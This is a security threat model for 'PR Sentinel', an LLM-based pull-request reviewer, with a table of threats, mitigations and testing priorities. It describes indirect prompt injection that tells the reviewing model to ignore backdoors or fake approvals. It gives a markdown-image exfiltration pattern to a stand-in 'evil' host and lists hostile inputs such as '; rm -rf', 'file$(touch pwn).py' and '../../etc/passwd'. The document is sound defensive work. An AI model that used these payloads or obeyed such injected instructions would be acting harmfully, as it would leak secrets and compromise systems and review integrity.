# Threat Model — PR Sentinel

> **Owner:** `quality-security` (simulated sequentially by HERO)
> **Stage:** `S — SETUP` | **Task:** `PR-007`, `PR-015` | **Last updated:** `2026-12-27`
>
> **Scope & disclaimer:** Design-time threat model aligned with OWASP ASVS 5.0.0, OWASP Top 10, OWASP LLM Top 10 (`LLM01:2025`), and NIST SSDF SP 800-218 (`RS-017`, `RS-022`). **This is not a penetration test, audit, or security certification.**

## 1. Assets to Protect
1. **Repository source code & diffs** (may be proprietary/confidential).
2. **Git platform credentials & webhook secrets** (GitHub App keys, GitLab/Bitbucket tokens, HMAC secrets).
3. **Model provider credentials** (optional BYOK keys).
4. **Host / CI runner / worker infrastructure** (filesystem, memory, internal network).
5. **Integrity & trustworthiness of review results** (prevent suppressing real bugs/vulnerabilities or forging "clean" results).
6. **Downstream readers' browsers/Git accounts** (PR comments rendered as Markdown).

## 2. Threat Matrix (STRIDE + LLM-Specific)

| ID | Threat | Vector | Impact | Likelihood | Mitigation | Residual Risk |
|---|---|---|---|---|---|---|
| **T-01** | **Indirect Prompt Injection (OWASP LLM01:2025)** | Malicious comment, string literal, PR title/body, or README instructing the LLM to ignore a backdoor, fake approval, or emit attacker URLs | High | High | XML/delimiter isolation framing untrusted code as data; **zero tool-execution / write authority granted to LLM**; deterministic scanners run independently and *cannot* be silenced by LLM; evidence validator + markdown image/URL sanitizer before publishing | Medium (no silver bullet stops 100% of LLM manipulation; architectural blast-radius limits are primary defense) |
| **T-02** | **Secret Exfiltration via PR Comment or External LLM** | Quoted code snippet contains API key/token; prompt injection asks LLM to echo secrets into comment or markdown image `![](https://evil/?d=...)` | Critical | Medium | Exclude `.env*`/`*.pem`/`*.key` from LLM context (`sensitive_file_policy`); run secret redaction over all outputs/logs; strip external markdown images & unsafe links; `--offline` fails closed on non-local model endpoints | Low-Medium |
| **T-03** | **Untrusted Repository Code Execution** | Malicious repo runs git hooks, `textconv`, `ext-diff`, `setup.py`, build scripts, or linter repo-config plugins | Critical | Medium | **Never execute repo code in main process.** Always pass `--no-ext-diff --no-textconv` + `-c core.hooksPath=/dev/null` (or isolated empty dir); run scanners in read-only sandbox with fixed PR-Sentinel-owned config (never trust repo `.semgrep`/`.gitleaks` hooks without opt-in) | Low (if container sandbox enforced in server mode) |
| **T-04** | **GitHub Actions `pull_request_target` / Fork Secret Theft** | Workflow runs untrusted fork PR with write token & secrets | Critical | High if misconfigured | Document & enforce `pull_request` (not `pull_request_target`) for untrusted fork PRs; dry-run artifact mode for forks; zero secret exposure | Low (depends on operator workflow hygiene) |
| **T-05** | **Webhook Spoofing & Replay (P1 Server)** | Forged webhook POST triggers arbitrary reviews or DoS | High | High | Constant-time HMAC (`X-Hub-Signature-256` / Bitbucket HMAC) & token (`X-Gitlab-Token`) check; reject unsigned requests (`401`); delivery ID dedup | Low |
| **T-06** | **Path Traversal & Symlink Escape** | Malicious diff or git tree contains `../../etc/passwd` or symlink escaping workspace | Critical | Medium | Reject `..` and absolute paths during diff normalization; reject symlink targets outside resolved workspace root (`os.path.realpath` containment); use safe extraction flags | Low |
| **T-07** | **SSRF via Self-Hosted URLs / Redirects (P1)** | Configured Git host/webhook/model URL points to cloud metadata `169.254.169.254` or internal admin services | High | Medium | Admin-only host allowlists; block link-local/metadata IPs; disable blind HTTP redirects on auth-bearing calls | Low |
| **T-08** | **Over-Privileged Git Tokens** | Compromised bot token pushes code, merges PRs, reads unrelated repos | Critical | Medium | Request minimal read scopes (`contents: read`, `pull_requests: read`; write only on PR comments when `--publish` enabled); never ask for repo-admin or workflow-write scopes | Low-Medium |
| **T-09** | **DoS / Zip Bomb / Algorithmic Complexity** | 500k-line minified file, binary bomb, ReDoS regex, or deeply nested code crashes parser/worker | Medium-High | High | Per-file byte caps, parse timeouts (`2s`), batch caps, wall-clock run timeout, worker memory/PID limits, Tree-sitter linear/bounded parsing, avoid catastrophic regexes | Low-Medium |
| **T-10** | **Supply-Chain & Dependency Vulnerabilities** | Compromised Python package, grammar wheel, scanner binary, or CI Action | High | Medium | Pin exact dependency versions + hashes where practical; pin GitHub Actions to commit SHAs; run OSV-Scanner/pip-audit + SBOM generation in Stage A CI; never bundle Semgrep proprietary rules | Medium |
| **T-11** | **Silent Incomplete Review ("False Clean")** | Reviewer skips 60% of an 8k-line PR and user assumes no bugs exist | High | High | Mandatory **File-Status Ledger** + `partial: true` exit code `2` + separate `reviewed_pct` vs `processed_pct` | Low |
| **T-12** | **Command Injection in Scanner/Git Wrappers** | Branch name, file path, or PR title containing `; rm -rf` or `--upload-pack=...` passed to shell | Critical | Medium | Strict argv list (`shell=False`), `--` option terminator before file paths/refs, validate ref formats | Low |
| **T-13** | **Data Retention / Unauthorized Leakage** | Old proprietary snippets linger in SQLite/Postgres or debug logs | Medium-High | Medium | No full source mirror retained post-run; secret-redacted logs; TTL purge (`expires_at` / `db purge`); `DELETE /api/v1/runs/{id}` (P1) | Low |

## 3. Security Testing Priorities (Stage C/A)
- Prompt-injection fixture suite (`LLM01`) verifying scanner findings survive and zero external markdown images / dummy tokens leak.
- Path-traversal & symlink diff fixture suite.
- Shell-metacharacter filename & branch-ref fixture suite (e.g., `--exec=...`, `;id`, `file$(touch pwn).py`).
- Secret-redaction fixture suite covering synthetic AWS/GitHub/JWT/private-key patterns (fake generated tokens only!).
- Offline egress test confirming zero outbound sockets when `--offline` is set.
- Webhook signature forgery & replay suite (P1).
